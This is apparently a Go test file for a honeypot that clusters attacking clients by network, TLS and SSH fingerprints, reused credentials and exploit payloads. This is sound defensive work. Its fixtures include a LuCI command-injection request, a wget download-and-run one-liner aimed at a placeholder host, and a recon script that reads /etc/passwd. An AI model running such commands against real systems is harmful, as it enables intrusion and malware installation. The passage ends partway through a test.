package core

import (
	"crypto/sha256"
	"crypto/tls"
	"crypto/x509"
	"encoding/hex"
	"errors"
	"fmt"
	"math/rand/v2"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"slices"
	"strings"
	"testing"
	"time"

	"golang.org/x/crypto/ssh"

	"labrea/internal/proto"
)

// clusterOfID is the cluster_id adversary id's events carry now.
func clusterOfID(t *testing.T, tr *Tracker, buf *evBuf, id string) string {
	t.Helper()
	tr.tel.Log("probe", map[string]any{"adversary": id})
	ev := buf.events("probe")
	c, _ := ev[len(ev)-1]["cluster_id"].(string)
	return c
}

func TestClusterSameIPAcrossServices(t *testing.T) {
	tr, buf, clk := trackTracker(t)
	a, _ := tr.Resolve(nil, "vite-dev-server|198.51.100.7")
	clk.add(time.Second)
	b, _ := tr.Resolve(nil, "ua:curl/8.5.0|198.51.100.7")
	clk.add(time.Second)
	c, _ := tr.Resolve(nil, "ssh|198.51.100.7")
	if a.ID == b.ID || b.ID == c.ID {
		t.Fatal("one adversary: clients must stay apart")
	}
	links := buf.events("cluster_link")
	if len(links) != 2 {
		t.Fatalf("links %v", links)
	}
	for _, l := range links {
		if l["rule"] != "ip" || l["cluster_id"] != a.ID {
			t.Fatalf("link %v", l)
		}
	}
	for _, x := range []*Adversary{a, b, c} {
		if v := viewOf(t, tr, x.ID); v.ClusterID != a.ID || v.ClusterSize != 3 || !slices.Equal(v.ClusterRules, []string{"ip"}) {
			t.Fatalf("view %+v", v)
		}
		if got := clusterOfID(t, tr, buf, x.ID); got != a.ID {
			t.Fatalf("event cluster_id %s", got)
		}
	}
}

func TestClusterIPWindow(t *testing.T) {
	tr, _, clk := trackTracker(t)
	a, _ := tr.Resolve(nil, "ua:one|198.51.100.7")
	clk.add(25 * time.Hour)
	b, _ := tr.Resolve(nil, "ua:two|198.51.100.7")
	if v := viewOf(t, tr, b.ID); v.ClusterID == a.ID || v.ClusterID != b.ID {
		t.Fatal("linked past the window")
	}
}

func TestClusterDNSNoIPLink(t *testing.T) {
	tr, _, clk := trackTracker(t)
	for _, kind := range []string{"dns", "krb"} {
		ip := map[string]string{"dns": "198.51.100.7", "krb": "203.0.113.7"}[kind]
		a, _ := tr.Resolve(nil, kind+"|"+ip)
		clk.add(time.Second)
		b, _ := tr.Resolve(nil, "ua:x|"+ip)
		if viewOf(t, tr, a.ID).ClusterID == viewOf(t, tr, b.ID).ClusterID {
			t.Fatalf("a %s source, which can be forged, joined a cluster", kind)
		}
	}
}

func TestClusterSharedAddressGuard(t *testing.T) {
	tr, buf, clk := trackTracker(t)
	var ids []string
	for i := range 7 {
		a, _ := tr.Resolve(nil, fmt.Sprintf("tls:t13d1516h2_%012d|ua:Mozilla/5.0|198.51.100.7", i))
		ids = append(ids, a.ID)
		clk.add(time.Second)
	}
	first := viewOf(t, tr, ids[0]).ClusterID
	for _, id := range ids[:6] {
		if viewOf(t, tr, id).ClusterID != first {
			t.Fatal("the first six clients are not linked")
		}
	}
	if viewOf(t, tr, ids[6]).ClusterID == first {
		t.Fatal("the seventh TLS client was linked")
	}
	if sh := buf.events("cluster_shared"); len(sh) != 1 || sh[0]["rule"] != "ip" || sh[0]["key"] != "198.51.100.7" || len(sh[0]["ja4s"].([]any)) != 7 {
		t.Fatalf("cluster_shared %v", sh)
	}
}

func TestClusterFPRule(t *testing.T) {
	tr, buf, clk := trackTracker(t)
	const ja4 = "t13d1516h2_8daaf6152771_02713d6af862"
	x, _ := tr.Resolve(nil, "tls:"+ja4+"|ua:Bot/1.0|198.51.100.7")
	clk.add(time.Second)
	y, _ := tr.Resolve(nil, "tls:"+ja4+"|ua:Bot/1.0|198.51.100.99")
	z, _ := tr.Resolve(nil, "tls:"+ja4+"|ua:Other/2.0|198.51.100.50")
	w, _ := tr.Resolve(nil, "tls:"+ja4+"|ua:Bot/1.0|203.0.113.5")
	clk.add(61 * time.Minute)
	v, _ := tr.Resolve(nil, "tls:"+ja4+"|ua:Bot/1.0|198.51.100.120")
	if c := viewOf(t, tr, y.ID); c.ClusterID != x.ID || !slices.Contains(c.ClusterRules, "fp") {
		t.Fatalf("same client from one /24: %+v", c)
	}
	// P3-16 (d): another User-Agent on the same TLS client from one /24 no longer stays apart; the
	// ja4 rule joins it (TestClusterJA4Rule), not the fp rule.
	if c := viewOf(t, tr, z.ID); c.ClusterID != x.ID || !slices.Contains(c.ClusterRules, "ja4") {
		t.Fatalf("same TLS client, another User-Agent, from one /24: %+v", c)
	}
	for _, o := range []*Adversary{w, v} {
		if viewOf(t, tr, o.ID).ClusterID == x.ID {
			t.Fatalf("%s linked", o.first)
		}
	}
	if l := buf.events("cluster_link"); len(l) != 2 || l[0]["rule"] != "fp" || l[1]["rule"] != "ja4" {
		t.Fatalf("links %v", l)
	}
}

// TestClusterJA4Rule: one TLS client from one /24 within an hour joins whatever its User-Agent and
// whether it sends a server name (the SNI flag of its JA4); another /24, another JA4 or a later hour
// does not. An address the ip rule found shared does not join by its JA4 either.
func TestClusterJA4Rule(t *testing.T) {
	tr, buf, clk := trackTracker(t)
	// without a server name a client sends one extension fewer: t13i1515h2 to t13d1516h2
	const sni, bare, other = "t13d1516h2_8daaf6152771_02713d6af862", "t13i1515h2_8daaf6152771_02713d6af862", "t13d1516h2_8daaf6152771_b1ff8ab2d16f"
	x, _ := tr.Resolve(nil, "tls:"+sni+"|ua:Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:128.0) Gecko/20100101 Firefox/128.0|198.51.100.137")
	clk.add(time.Second)
	y, _ := tr.Resolve(nil, "tls:"+bare+"|ua:Mozilla/5.0 zgrab/0.x|198.51.100.140")
	z, _ := tr.Resolve(nil, "tls:"+sni+"|ua:Mozilla/5.0 zgrab/0.x|203.0.113.140")
	w, _ := tr.Resolve(nil, "tls:"+other+"|ua:Mozilla/5.0 zgrab/0.x|198.51.100.141")
	clk.add(61 * time.Minute)
	v, _ := tr.Resolve(nil, "tls:"+sni+"|ua:Mozilla/5.0 zgrab/0.x|198.51.100.142")
	if c := viewOf(t, tr, y.ID); c.ClusterID != x.ID || fmt.Sprint(c.ClusterRules) != "[ja4]" {
		t.Fatalf("one TLS client, another User-Agent and no server name, from one /24: %+v", c)
	}
	for _, o := range []*Adversary{z, w, v} {
		if viewOf(t, tr, o.ID).ClusterID == x.ID {
			t.Fatalf("%s linked", o.first)
		}
	}
	if l := buf.events("cluster_link"); len(l) != 1 || l[0]["rule"] != "ja4" {
		t.Fatalf("links %v", l)
	}

	// the shared-address guard: 192.0.2.20 shows 7 TLS clients, so a client of p's JA4 from it
	// (another User-Agent) does not join p, which came from 192.0.2.10 in the same /24
	tr2, _, clk2 := trackTracker(t)
	p, _ := tr2.Resolve(nil, "tls:"+sni+"|ua:ToolA/1.0|192.0.2.10")
	for i := range ipSharedJA4 + 1 {
		clk2.add(time.Second)
		tr2.Resolve(nil, fmt.Sprintf("tls:t13d1516h2_%012d_000000000000|ua:Mozilla/5.0|192.0.2.20", i))
	}
	clk2.add(time.Second)
	q, _ := tr2.Resolve(nil, "tls:"+sni+"|ua:ToolB/2.0|192.0.2.20")
	if viewOf(t, tr2, q.ID).ClusterID == viewOf(t, tr2, p.ID).ClusterID {
		t.Fatal("a shared address joined by its JA4")
	}
	clk2.add(time.Second)
	r, _ := tr2.Resolve(nil, "tls:"+sni+"|ua:ToolC/3.0|192.0.2.30")
	if viewOf(t, tr2, r.ID).ClusterID != viewOf(t, tr2, p.ID).ClusterID {
		t.Fatal("an address that is not shared did not join by its JA4")
	}
}

func TestClusterNeverJA4Alone(t *testing.T) {
	tr, _, clk := trackTracker(t)
	seen := map[string]bool{}
	for i := range 10 {
		a, _ := tr.Resolve(nil, fmt.Sprintf("tls:t13d1516h2_8daaf6152771_02713d6af862|ua:Agent-%d|2001:db8:%x::7", i, i+1))
		seen[viewOf(t, tr, a.ID).ClusterID] = true
		clk.add(time.Second)
	}
	if len(seen) != 10 {
		t.Fatalf("%d clusters", len(seen))
	}
}

func TestClusterCredLink(t *testing.T) {
	tr, buf, clk := trackTracker(t)
	a, _ := tr.Resolve(nil, "ua:one|198.51.100.7")
	sec := tr.Issue(a, "ssh", "root@db01")
	clk.add(time.Second)
	b, _ := tr.Resolve(nil, "ua:two|203.0.113.9")
	if !tr.CheckIssued(b, "ssh", "root@db01", sec) || tr.Root(b) != a {
		t.Fatal("no merge")
	}
	if l := buf.events("cluster_link"); len(l) != 1 || l[0]["rule"] != "cred" || l[0]["cluster_id"] != a.ID || l[0]["merged_cluster"] != b.ID {
		t.Fatalf("links %v", l)
	}
	tr.LureKey, tr.Lures = []byte("lure-key-0123456789abcdef"), []string{"kit1"}
	pw := LurePassword(tr.LureKey, "kit1", "ssh", "deploy@web01")
	c, _ := tr.Resolve(nil, "ua:three|192.0.2.10")
	d, _ := tr.Resolve(nil, "ua:four|192.0.2.11")
	if !tr.CheckIssued(c, "ssh", "deploy@web01", pw) || !tr.CheckIssued(d, "ssh", "deploy@web01", pw) {
		t.Fatal("lure credential refused")
	}
	if l := buf.events("cluster_link"); len(l) != 1 || viewOf(t, tr, c.ID).ClusterID == viewOf(t, tr, d.ID).ClusterID {
		t.Fatal("a lure credential linked two scanners")
	}
}

func TestPayloadTemplate(t *testing.T) {
	k1 := payloadTemplate("POST", "/cgi-bin/luci/;stok=/locale?form=country&cb=http://198.51.100.7:8080/x.sh", []byte("token=AbC123dEf456gHi789jKl012mNo345pQ&n=17"))
	k2 := payloadTemplate("POST", "/cgi-bin/luci/;stok=/locale?form=country&cb=http://203.0.113.9:9090/x.sh", []byte("token=Zx9Yw8Vu7Ts6Rq5Po4Nm3Lk2Ji1Hg0Fe&n=42"))
	if k1 == "" || k1 != k2 || len(k1) != 32 {
		t.Fatalf("%q %q", k1, k2)
	}
	if k := payloadTemplate("GET", "/.env", nil); k != "" {
		t.Fatalf("GET /.env: %q", k)
	}
	if k3 := payloadTemplate("POST", "/cgi-bin/luci/;stok=/locale?form=country&cb=http://198.51.100.7:8080/x.sh", []byte("cmd=wget")); k3 == k1 {
		t.Fatal("the body does not count")
	}
}

func TestClusterTemplateScope(t *testing.T) {
	const target = "/cgi-bin/luci/;stok=/locale?form=country&cb=http://192.0.2.1:8080/x.sh"
	run := func(tr *Tracker, ips ...string) []string {
		s := &Server{T: tr}
		var ids, out []string
		for _, ip := range ips {
			a, _ := tr.Resolve(nil, "ua:exploit|"+ip)
			if s.tplSignal(a, ip, "POST", target, []byte("x=1"), 2) == "" {
				t.Fatal("no template")
			}
			ids = append(ids, a.ID)
		}
		for _, id := range ids {
			out = append(out, viewOf(t, tr, id).ClusterID)
		}
		return out
	}
	tr, _, _ := trackTracker(t)
	if c := run(tr, "198.51.100.7", "198.51.100.200", "203.0.113.9"); c[0] != c[1] || c[2] == c[0] {
		t.Fatalf("by /16: %v", c)
	}
	tr2, _, _ := trackTracker(t)
	tr2.IOC, _ = LoadIOCs("", nil)
	asn, err := parseASN(strings.NewReader("198.51.100.0\t198.51.100.255\t64500\tZZ\tEXAMPLE-NET\n203.0.113.0\t203.0.113.255\t64500\tZZ\tEXAMPLE-NET\n"))
	if err != nil {
		t.Fatal(err)
	}
	tr2.IOC.ASN = asn
	if c := run(tr2, "198.51.100.7", "203.0.113.9"); c[0] != c[1] {
		t.Fatalf("one AS: %v", c)
	}
	// a request a tunnel or a shell's tools made comes from the world's hosts: it links nothing
	tr3, _, _ := trackTracker(t)
	s := &Server{T: tr3}
	a, _ := tr3.Resolve(nil, "ua:x|198.51.100.7")
	b, _ := tr3.Resolve(nil, "ua:y|203.0.113.9")
	s.tplSignal(a, "10.20.1.10", "POST", target, []byte("x=1"), 2)
	s.tplSignal(b, "10.20.1.10", "POST", target, []byte("x=1"), 2)
	if viewOf(t, tr3, a.ID).ClusterID == viewOf(t, tr3, b.ID).ClusterID {
		t.Fatal("an internal address linked two sessions")
	}
}

func TestClusterOlderWins(t *testing.T) {
	tr, buf, clk := trackTracker(t)
	x, _ := tr.Resolve(nil, "ua:x|198.51.100.7")
	clk.add(time.Minute)
	y, _ := tr.Resolve(nil, "ua:y|203.0.113.9")
	tr.Signal(x, "tpl", "k1", "")
	tr.Signal(y, "tpl", "k1", "")
	if got := clusterOfID(t, tr, buf, y.ID); got != x.ID {
		t.Fatalf("younger joins older: %s", got)
	}
	clk.add(time.Minute)
	p, _ := tr.Resolve(nil, "ua:p|198.51.100.8")
	clk.add(time.Minute)
	q, _ := tr.Resolve(nil, "ua:q|203.0.113.10")
	tr.Signal(q, "tpl", "k2", "") // the younger shows it first
	tr.Signal(p, "tpl", "k2", "")
	if got := clusterOfID(t, tr, buf, q.ID); got != p.ID {
		t.Fatalf("the older wins whoever showed it first: %s", got)
	}
	r, _ := tr.Resolve(nil, "ua:r|198.51.100.9")
	s, _ := tr.Resolve(nil, "ua:s|203.0.113.11")
	tr.Signal(r, "tpl", "k3", "")
	tr.Signal(s, "tpl", "k3", "")
	if want := min(r.ID, s.ID); clusterOfID(t, tr, buf, r.ID) != want || clusterOfID(t, tr, buf, s.ID) != want {
		t.Fatal("a tie goes to the smaller ID")
	}
}

func TestClusterSignalLinkCap(t *testing.T) {
	tr, buf, clk := trackTracker(t)
	var ids []string
	for i := range sigLinkMax + 1 {
		a, _ := tr.Resolve(nil, fmt.Sprintf("ua:bot|198.51.100.%d", i+1))
		tr.Signal(a, "tpl", "k", "")
		ids = append(ids, a.ID)
		clk.add(time.Second)
	}
	if v := viewOf(t, tr, ids[sigLinkMax-1]); v.ClusterID != ids[0] || v.ClusterSize != sigLinkMax {
		t.Fatalf("the 64th: %+v", v)
	}
	if viewOf(t, tr, ids[sigLinkMax]).ClusterID != ids[sigLinkMax] {
		t.Fatal("the 65th was linked")
	}
	if s := tr.sigs["tpl\x00k"]; !s.shared || len(buf.events("cluster_shared")) != 1 {
		t.Fatal("not marked shared")
	}
}

func TestClusterSigCap(t *testing.T) {
	defer func(n int) { sigMax = n }(sigMax)
	sigMax = 100
	tr, _, _ := trackTracker(t)
	a, _ := tr.Resolve(nil, "ua:x|198.51.100.7")
	for i := range sigMax + 1 {
		tr.Signal(a, "tpl", fmt.Sprint(i), "")
	}
	if len(tr.sigs) > sigMax {
		t.Fatalf("%d signals", len(tr.sigs))
	}
}

func TestClusterMembersCap(t *testing.T) {
	tr, _, clk := trackTracker(t)
	var first string
	for i := range 70 {
		a, _ := tr.Resolve(nil, fmt.Sprintf("ua:bot|198.51.100.%d", i+1))
		if i == 0 {
			first = a.ID
		}
		if i < 60 {
			tr.Signal(a, "tpl", "k1", "")
		}
		if i >= 59 {
			tr.Signal(a, "tpl", "k2", "")
		}
		clk.add(time.Second)
	}
	tr.mu.Lock()
	c := clusterRoot(advByIDLocked(tr, first).cl)
	n, m := c.N, len(c.Members)
	tr.mu.Unlock()
	if n != 70 || m != clusterMembersMax {
		t.Fatalf("N %d, members %d", n, m)
	}
}

// advByIDLocked is advByID with tr.mu held.
func advByIDLocked(tr *Tracker, id string) *Adversary {
	for _, a := range tr.keys {
		if a = root(a); a.ID == id {
			return a
		}
	}
	return nil
}

func TestClusterEventsCarryClusterID(t *testing.T) {
	tr, buf, clk := trackTracker(t)
	a, _ := tr.Resolve(nil, "ua:one|198.51.100.7")
	clk.add(time.Second)
	b, _ := tr.Resolve(nil, "ua:two|198.51.100.7")
	c, _ := tr.Resolve(nil, "ua:three|203.0.113.9")
	tr.Advance(b, 1)
	tr.tel.Log("probe", map[string]any{"adversary": c.ID, "cluster_id": "kept"})
	tr.tel.Log("listener", map[string]any{"service": "smb"})
	n := 0
	for _, e := range buf.events("") {
		id, _ := e["adversary"].(string)
		if id == "" {
			if _, set := e["cluster_id"]; set {
				t.Fatalf("an event of no adversary has a cluster: %v", e)
			}
			continue
		}
		n++
		want := map[string]string{a.ID: a.ID, b.ID: a.ID, c.ID: c.ID}[id]
		switch e["event"] {
		case "probe":
			want = "kept"
		case "adversary_new": // logged before its first signal: its own cluster then
			want = id
		case "cluster_link":
			continue // its cluster_id is the winner's, set by the tracker
		}
		if e["cluster_id"] != want {
			t.Fatalf("event %v: want cluster %s", e, want)
		}
	}
	if n < 5 {
		t.Fatalf("%d events", n)
	}
}

func TestClusterSurvivesRestart(t *testing.T) {
	tr, _, clk := trackTracker(t)
	a, _ := tr.Resolve(nil, "ua:one|198.51.100.7")
	clk.add(time.Second)
	b, _ := tr.Resolve(nil, "ua:two|198.51.100.7")
	if viewOf(t, tr, b.ID).ClusterID != a.ID {
		t.Fatal("not linked")
	}
	clk.add(time.Minute)
	tr2, buf2, st := trackReload(t, tr, trackPath(t), clk)
	if st.Clusters < 1 || st.Signals < 1 {
		t.Fatalf("load %+v", st)
	}
	if got := clusterOfID(t, tr2, buf2, b.ID); got != a.ID {
		t.Fatalf("b's events: %s", got)
	}
	c, _ := tr2.Resolve(nil, "ua:three|198.51.100.7")
	if v := viewOf(t, tr2, c.ID); v.ClusterID != a.ID || v.ClusterSize != 3 {
		t.Fatalf("third client %+v", v)
	}
}

// TestTrackerAdvCap: past advCap the oldest idle adversaries are forgotten, so a flood of new
// sources never grows the tracker past the cap.
func TestTrackerAdvCap(t *testing.T) {
	defer func(n int) { advCap = n }(advCap)
	advCap = 50
	tr, _, clk := trackTracker(t)
	var first string
	for i := range 60 {
		a, _ := tr.Resolve(nil, fmt.Sprintf("ua:bot|198.51.100.%d", i+1))
		if i == 0 {
			first = a.ID
		}
		clk.add(time.Second)
		if n := len(tr.Snapshot()); n > advCap {
			t.Fatalf("%d adversaries", n)
		}
	}
	if advByID(tr, first) != nil {
		t.Fatal("the oldest is still held")
	}
	if _, isNew := tr.Resolve(nil, "ua:bot|198.51.100.60"); isNew {
		t.Fatal("the newest was forgotten")
	}
}

// TestTrackerAdvCapSpoofable: past the cap, DNS and Kerberos sources, whose UDP source can be
// forged, share one adversary per kind and /24.
func TestTrackerAdvCapSpoofable(t *testing.T) {
	defer func(n int) { advCap = n }(advCap)
	advCap = 20
	tr, _, _ := trackTracker(t)
	d1, _ := tr.Resolve(nil, "dns|192.0.2.1")
	d2, _ := tr.Resolve(nil, "dns|192.0.2.2")
	if d1.ID == d2.ID {
		t.Fatal("below the cap each source is its own")
	}
	for i := range advCap {
		tr.Resolve(nil, fmt.Sprintf("ua:bot|203.0.113.%d", i+1))
	}
	x1, _ := tr.Resolve(nil, "dns|198.51.100.1")
	x2, _ := tr.Resolve(nil, "dns|198.51.100.2")
	k1, _ := tr.Resolve(nil, "krb|198.51.100.3")
	k2, _ := tr.Resolve(nil, "krb|198.51.100.4")
	if x1.ID != x2.ID || k1.ID != k2.ID || x1.ID == k1.ID {
		t.Fatal("past the cap one /24 should make one adversary per kind")
	}
	if n := len(tr.Snapshot()); n > advCap {
		t.Fatalf("%d adversaries", n)
	}
}

func TestClusterSSHRule(t *testing.T) {
	tr, _, clk := trackTracker(t)
	s := &Server{T: tr}
	const ver = "SSH-2.0-libssh2_1.10.0"
	try := func(ip, version, hassh string) string {
		clk.add(time.Second)
		a, _ := tr.Resolve(nil, "ssh|"+ip)
		s.sshSignal(a, ip, version, hassh)
		return a.ID
	}
	a := try("198.51.100.7", ver, "")
	b := try("198.51.100.9", ver, "")
	c := try("203.0.113.9", ver, "")     // another /24
	d := try("198.51.100.11", ver, "h1") // another HASSH: the HASSH counts, not the version
	e := try("198.51.100.12", "Other", "h1")
	f := try("198.51.100.13", "", "") // nothing to match
	va, vb := viewOf(t, tr, a), viewOf(t, tr, b)
	if va.ClusterID != a || vb.ClusterID != a || fmt.Sprint(va.ClusterRules) != "[ssh]" {
		t.Fatalf("one version in one /24: %+v %+v", va, vb)
	}
	if viewOf(t, tr, c).ClusterID == a || viewOf(t, tr, d).ClusterID == a || viewOf(t, tr, f).ClusterID != f {
		t.Fatal("joined across /24s, HASSHes or an empty version")
	}
	if viewOf(t, tr, e).ClusterID != d {
		t.Fatal("one HASSH in one /24 did not join")
	}
}

// TestClusterSSHAttemptSignal: an SSH login attempt records the ssh signal of its client's HASSH,
// not of its version, once the HASSH is known.
func TestClusterSSHAttemptSignal(t *testing.T) {
	s, buf := trackServer(t)
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	go s.ServeSSH(ln, "bwp-db01")
	if cl, err := ssh.Dial("tcp", ln.Addr().String(), &ssh.ClientConfig{User: "bwpadmin", Auth: []ssh.AuthMethod{ssh.Password("Winter2026!")},
		ClientVersion: "SSH-2.0-TrackKit_1.0", HostKeyCallback: ssh.InsecureIgnoreHostKey(), Timeout: 5 * time.Second}); err == nil {
		cl.Close() // the attempt is what counts, not its result
	}
	var h string
	for _, e := range buf.events("cred_tried") {
		h, _ = e["hassh"].(string)
	}
	if len(h) != 32 {
		t.Fatalf("no HASSH on cred_tried: %v", buf.events("cred_tried"))
	}
	byHASSH := "ssh\x00" + Hash("h\x00" + h)[:32] + "|" + clientNet("127.0.0.1")
	byVersion := "ssh\x00" + Hash("v\x00SSH-2.0-TrackKit_1.0")[:32] + "|" + clientNet("127.0.0.1")
	s.T.mu.Lock()
	_, ok := s.T.sigs[byHASSH]
	_, old := s.T.sigs[byVersion]
	s.T.mu.Unlock()
	if !ok || old {
		t.Fatalf("ssh signal by HASSH %v, by version %v", ok, old)
	}
}

// TestClusterTemplateFromRequests: two clients that send one exploit from one /16 join by its
// template, and their request events carry it.
func TestClusterTemplateFromRequests(t *testing.T) {
	s, buf := trackServer(t)
	const target = "/cgi-bin/luci/;stok=/locale?form=country&operation=write&country=$(id)"
	post := func(ip, ua, tok string) {
		req := httptest.NewRequest("POST", target, strings.NewReader("token="+tok+"&cmd=wget+http://192.0.2.1/x.sh"))
		req.RemoteAddr = ip + ":40000"
		req.Header.Set("User-Agent", ua)
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		s.ServeHTTP(httptest.NewRecorder(), req)
	}
	post("198.51.100.7", "ExploitKitA/1.0", "AbC123dEf456gHi789jKl012mNo345pQ")
	post("198.51.100.200", "ExploitKitB/2.0", "Zx9Yw8Vu7Ts6Rq5Po4Nm3Lk2Ji1Hg0Fe")
	var reqs []map[string]any
	for _, e := range buf.events("request") {
		if e["method"] == "POST" {
			reqs = append(reqs, e)
		}
	}
	if len(reqs) != 2 {
		t.Fatalf("requests %v", reqs)
	}
	tpl, _ := reqs[0]["tpl"].(string)
	if len(tpl) != 32 || reqs[1]["tpl"] != tpl {
		t.Fatalf("templates %v %v", reqs[0]["tpl"], reqs[1]["tpl"])
	}
	a, b := reqs[0]["adversary"].(string), reqs[1]["adversary"].(string)
	if a == b || reqs[1]["cluster_id"] != a || !slices.Contains(viewOf(t, s.T, b).ClusterRules, "tpl") {
		t.Fatalf("not one cluster: %v", reqs[1])
	}
}

// trackViteURI is one of the Vite bot's recorded requests (internal/vite/testdata/payloads-20261224).
func trackViteURI(t *testing.T, name string) string {
	t.Helper()
	b, err := os.ReadFile("../vite/testdata/payloads-20261224/" + name)
	if err != nil {
		t.Fatal(err)
	}
	return strings.TrimSpace(string(b))
}

// trackRandText is n characters drawn from alphabet, from a fixed seed.
func trackRandText(seed uint64, alphabet string, n int) string {
	r := rand.New(rand.NewPCG(seed, seed))
	b := make([]byte, n)
	for i := range b {
		b[i] = alphabet[r.IntN(len(alphabet))]
	}
	return string(b)
}

// TestPayloadSum: a request whose target or body holds an encoded run of 512 characters or more
// with a high entropy has a payload sum: the SHA-256 of its exact target, a newline and its body.
// A short or repetitive run, or one past the scan limit, has none.
func TestPayloadSum(t *testing.T) {
	u1, u2 := trackViteURI(t, "1.uri"), trackViteURI(t, "2.uri")
	s1 := payloadSum(u1, nil)
	if want := sha256.Sum256([]byte(u1 + "\n")); s1 != hex.EncodeToString(want[:]) {
		t.Fatalf("1.uri: %q", s1)
	}
	if s2 := payloadSum(u2, nil); s2 == "" || s2 == s1 || payloadSum(u1, nil) != s1 {
		t.Fatalf("2.uri: %q", s2)
	}
	const b64 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
	run := trackRandText(1, b64, payloadRunMin)
	hexRun := trackRandText(2, "0123456789abcdef", payloadRunMin)
	for _, c := range []struct {
		why, target, body string
		want              bool
	}{
		{"a base64 run", "/x?" + run, "", true},
		{"one character short", "/x?" + run[:payloadRunMin-1], "", false},
		{"hex: 4 bits a character", "/x?" + hexRun, "", true},
		{"long, but no entropy", "/x?" + strings.Repeat("A", 4096), "", false},
		{"2 bits a character", "/x?" + strings.Repeat("abcd", 512), "", false},
		{"in the body", "/upload", "data=" + run, true},
		{"past the scan limit", "/upload", strings.Repeat(" ", payloadScanMax) + run, false},
		{"percent-encoding keeps the run", "/x?" + run[:300] + "%22" + run[300:], "", true},
		{"a broken run", "/x?" + run[:300] + "(" + run[300:], "", false},
		{"two short runs", "/@id/x.js?import&t=" + trackRandText(3, b64, 400), "x=" + run[:400], false},
	} {
		if got := payloadSum(c.target, []byte(c.body)) != ""; got != c.want {
			t.Errorf("%s: %v, want %v", c.why, got, c.want)
		}
	}
}

// TestClusterPayloadRule: one request sent byte for byte from two networks far apart joins them by
// its payload sum (the payload rule), which the template rule's AS or /16 scope would not; another
// payload does not. The sum is an observable (payload_sha256) of each adversary that sent it.
func TestClusterPayloadRule(t *testing.T) {
	tr, buf, clk := trackTracker(t)
	tr.IOC, _ = LoadIOCs("", nil)
	s := &Server{T: tr}
	u1, u2 := trackViteURI(t, "1.uri"), trackViteURI(t, "2.uri")
	send := func(ip, uri string) string {
		clk.add(time.Second)
		a, _ := tr.Resolve(nil, "vite-dev-server|"+ip)
		s.tplSignal(a, ip, "GET", uri, nil, 0)
		return a.ID
	}
	x := send("198.51.100.7", u1)
	y := send("203.0.113.9", u1)
	z := send("192.0.2.10", u2)
	if c := viewOf(t, tr, y); c.ClusterID != x || fmt.Sprint(c.ClusterRules) != "[payload]" {
		t.Fatalf("one payload from two networks: %+v", c)
	}
	if viewOf(t, tr, z).ClusterID == x {
		t.Fatal("another payload joined")
	}
	if l := buf.events("cluster_link"); len(l) != 1 || l[0]["rule"] != "payload" {
		t.Fatalf("links %v", l)
	}
	sum := payloadSum(u1, nil)
	tr.IOC.mu.Lock()
	o := tr.IOC.obs["payload_sha256\x00"+sum]
	n := tr.IOC.n["payload_sha256"]
	tr.IOC.mu.Unlock()
	if o == nil || n != 2 || !slices.Contains(o.Advs, x) || !slices.Contains(o.Advs, y) || o.Count != 2 {
		t.Fatalf("observable %+v, %d of the kind", o, n)
	}
	var iocs int
	for _, e := range buf.events("ioc") {
		if e["kind"] == "payload_sha256" {
			iocs++
		}
	}
	if iocs != 3 {
		t.Fatalf("%d payload_sha256 ioc events", iocs)
	}
	// past the window it links no more
	clk.add(25 * time.Hour)
	if w := send("192.0.2.200", u1); viewOf(t, tr, w).ClusterID == x {
		t.Fatal("joined past the window")
	}
}

// TestClusterPayloadFromVite: the Vite bot's exploit request, sent by two clients far apart, joins
// them through the Vite plug-in's own request path.
func TestClusterPayloadFromVite(t *testing.T) {
	s, _ := trackServer(t)
	s.T.IOC, _ = LoadIOCs("", s.P)
	u := trackViteURI(t, "1.uri")
	var ids []string
	for _, ip := range []string{"198.51.100.7", "203.0.113.9"} {
		req, err := http.NewRequest("GET", u, nil)
		if err != nil {
			t.Fatal(err)
		}
		req.RemoteAddr = ip + ":40000"
		_, a, err := s.serviceStep(s.service("vite"), req)
		if err != nil {
			t.Fatal(err)
		}
		ids = append(ids, s.T.Root(a).ID)
	}
	if c := viewOf(t, s.T, ids[1]); c.ClusterID != ids[0] || !slices.Contains(c.ClusterRules, "payload") {
		t.Fatalf("one exploit from two networks: %+v", c)
	}
	if s.T.IOC.n["payload_sha256"] != 1 {
		t.Fatalf("%d payload_sha256 observables", s.T.IOC.n["payload_sha256"])
	}
}

// trackScript is a made-up host check script of more than 1 KiB, as one tool runs it over ssh exec.
var trackScript = func() string {
	var b strings.Builder
	for i, c := range []string{"uname -a", "cat /proc/uptime", "cat /proc/sys/kernel/osrelease", "cat /proc/sys/kernel/hostname",
		"cat /proc/sys/kernel/random/boot_id", "cat /proc/self/status", "ls -l /proc/1/exe", "cat /etc/debian_version", "nproc",
		"free -m", "df -h /", "id", "whoami", "hostname", "uptime", "cat /etc/os-release", "ls -la /root", "ps aux", "ss -tlnp",
		"ip a", "cat /etc/passwd", "lscpu", "stat /bin/sh", "which docker", "crontab -l"} {
		fmt.Fprintf(&b, "%s >/dev/null 2>&1; echo __CHK_%d_$?__; ", c, i+1)
	}
	return b.String()
}()

// TestClusterExecRule: an ssh exec command's template links within the client's /16 (no AS table);
// a script of 1 KiB or more links in any network. A command from an address that is not the
// client's links nothing.
func TestClusterExecRule(t *testing.T) {
	if len(trackScript) < execGlobalMin {
		t.Fatalf("the script is %d bytes", len(trackScript))
	}
	tr, buf, clk := trackTracker(t)
	s := &Server{T: tr}
	run := func(ip, peer, cmd string) string {
		clk.add(time.Second)
		a, _ := tr.Resolve(nil, "ssh|"+ip)
		s.execSignal(a, peer, cmd)
		return a.ID
	}
	const oneLiner = "cd /tmp && wget -q http://192.0.2.1/bins/x86 -O .x && chmod 755 .x && ./.x ssh.exec; rm -f .x"
	a := run("198.51.100.7", "198.51.100.7:40000", trackScript)
	b := run("203.0.113.9", "203.0.113.9:40001", trackScript)
	c := run("192.0.2.10", "192.0.2.10:40002", oneLiner)
	d := run("203.0.113.50", "203.0.113.50:40003", oneLiner)
	e := run("192.0.2.77", "192.0.2.77:40004", oneLiner)
	f := run("198.51.100.20", "10.20.1.10:22", trackScript)
	if v := viewOf(t, tr, b); v.ClusterID != a || fmt.Sprint(v.ClusterRules) != "[tpl]" {
		t.Fatalf("one script from two networks: %+v", v)
	}
